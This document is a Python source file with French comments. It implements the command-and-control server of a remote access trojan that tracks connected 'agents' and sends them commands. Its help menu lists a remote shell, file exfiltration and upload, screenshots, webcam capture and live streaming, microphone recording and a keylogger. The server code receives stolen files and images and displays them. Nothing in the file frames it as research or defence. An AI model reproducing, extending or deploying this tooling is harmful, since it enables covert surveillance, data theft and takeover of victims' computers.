import socket
import threading
import time
import cv2
import numpy as np
from client.capture import webcam_stream
from server.config import WINDOW_TITLE, logger, ADDR, SERVER, DEFAULT_PORT
from common.config import DISCONNECT_MESSAGE, FORMAT
from common.protocol import (
    TYPE_ERROR,
    read_file_bytes,
    save_file_bytes,
    send_message,
    recv_message,
    TYPE_FILE,
    TYPE_TEXT,
    TYPE_IMAGE,
)
from server.viewer import view_webcam_stream


agents: dict[int, tuple[socket.socket, tuple[str, int]]] = {}
agents_lock = threading.Lock()
running = True


def main(argv: list[str] | None = None) -> None:
    """fonction main du programme"""
    logger.info(f"lancement du programme '{WINDOW_TITLE}'")
    logger.info("[starting] server is starting...")
    start_server()


def accept_loop(server_sock: socket.socket) -> None:
    """Tourne en arrière-plan pour accepter les connexions des agents."""
    agent_id = 1
    while running:
        try:
            conn, addr = server_sock.accept()
            with agents_lock:
                agents[agent_id] = (conn, addr)
            agent_id += 1
        except OSError:
            logger.warning("impossible d'accepter les connecions des agents")
            break

def show_help() -> None:
    """Affiche l'aide des commandes du serveur et des agents."""
    aide = """
=== Commandes serveur ===
  list                         : Affiche les agents connectés
  interact agent <id>          : Ouvre une session avec l'agent <id>
  help                         : Affiche ce menu d'aide
  exit                         : Arrête le serveur


=== Commandes agents ===
  shell                        : Ouvre un shell interractif
  download <distant>           : Télécharge un fichier depuis l'agent
  upload <local> <distant>     : Envoie un fichier vers l'agent
  search <fichier>             : Cherche un fichier dpuis l'agent
  screenshot                   : Capture l'écran de l'agent
  webcam_snapshot              : Prend une photo avec la webcam
  webcam_stream                : Lance le flux vidéo webcam ('q' pour quitter)
  record_audio <secondes>      : Enregistre le micro de l'agent
  keylogger start|stop|dump    : Contrôle le keylogger
  shutdown                     : Ferme la session et arrête l'agent
"""
    logger.info(aide)

def command_loop(server_sock: socket.socket) -> None:
    """Tourne dans le thread principal pour lire tes commandes."""
    global running
    while running:
        cmd = input("server> ").strip().lower().split(" ")
        if cmd[0] == "help":
            show_help()
        elif cmd[0] == "list":
            with agents_lock:
                if not agents:
                    logger.info("Aucun agent connecté.")
                for aid, (_, addr) in agents.items():
                    logger.info(f"Agent {aid} : {addr[0]}:{addr[1]}")

        elif len(cmd) == 3 and cmd[0] == "interact" and cmd[1] == "agent" and cmd[2].isnumeric():
            with agents_lock:
                agent = agents.get(int(cmd[2]))
            if agent is None:
                logger.info("L'agent n'existe pas, tapez 'list' pour voir les agents disponibles.")
            else:
                sock, addr = agent
                logger.info(f"Connexion à l'agent {cmd[2]}")
                handle_agent(int(cmd[2]), sock, addr)

        elif cmd[0] == "exit":
            logger.info("Arrêt du serveur...")
            running = False
            server_sock.close()
            break

        elif cmd == [""]:
            continue

        else:
            logger.warning(f"Commande inconnue : {' '.join(cmd)} (tapez 'help' pour voir les commandes)")


def handle_agent(aid: int, connection: socket.socket, address: tuple[str, int]) -> None:
    """fonction qui sert à envoyé et recevoir  des message de l'agent"""
    connected = True
    while connected:
        cmd = input(f"rat agent {aid}> ").strip().encode(FORMAT)

        if cmd.decode(FORMAT) == "exit":
            break
        
        try:
            send_message(connection, TYPE_TEXT, cmd)
            if cmd.decode(FORMAT) == "webcam_stream":
                logger.info("tape 'q' pour quitter le stream")
                view_webcam_stream(connection)
                continue
            msg_type, data = recv_message(connection)
        except (ConnectionError, OSError):
            logger.warning(f"Connexion perdue avec l'agent {aid}")
            connected = False
            break
        
        if msg_type == TYPE_TEXT:
            txt = data.decode(FORMAT)
            if txt == DISCONNECT_MESSAGE:
                logger.warning(f"L'agent {aid} s'est déconnecté")
                connected = False
                break
            elif txt.startswith(TYPE_FILE):
                file_chemin = txt.split(":")
                try:
                    file_data = read_file_bytes(file_chemin[1])
                    send_message(connection, f"{TYPE_FILE}:{file_chemin[2]}", file_data)
                except FileNotFoundError as err:
                    logger.warning(f"{err}")
            else:
                logger.info(txt)


        elif msg_type == TYPE_ERROR:
            err = data.decode(FORMAT)
            logger.warning(err)

        elif msg_type.startswith(TYPE_FILE):
            save_file_bytes(msg_type.split(":")[1], data)
        
        elif msg_type == TYPE_IMAGE:
            image_path = f"screen/{time.strftime('%d-%m-%Y-%H-%M-%S', time.localtime())}.jpg"
            save_file_bytes(f"{image_path}", data)
            logger.info(f"l'image à était enregistrer dans {image_path}")
            img = cv2.imdecode(np.frombuffer(data, dtype=np.uint8), cv2.IMREAD_COLOR)
            if img is not None:
                win_name = f"Agent {aid}"
                cv2.imshow(win_name,img)
                try:
                    while cv2.getWindowProperty(win_name, cv2.WND_PROP_VISIBLE) >= 1:
                        if cv2.waitKey(50) != -1:
                            break
                except:
                    pass
                cv2.destroyAllWindows()
        
        else:
            logger.warning("le type du message pas pris en charge")

    if not connected:
        connection.close()
        with agents_lock:
            agents.pop(aid, None)


def start_server() -> None:
    """fonction qui lance le server"""
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind(ADDR)
    server.listen()
    logger.info(f"[listening] le serveur ecoute en {SERVER}:{DEFAULT_PORT}")
    listener_thread = threading.Thread(
        target=accept_loop,
        args=(server,),
        daemon=True,
    )
    listener_thread.start()
    command_loop(server)

if __name__ == "__main__":
    main()

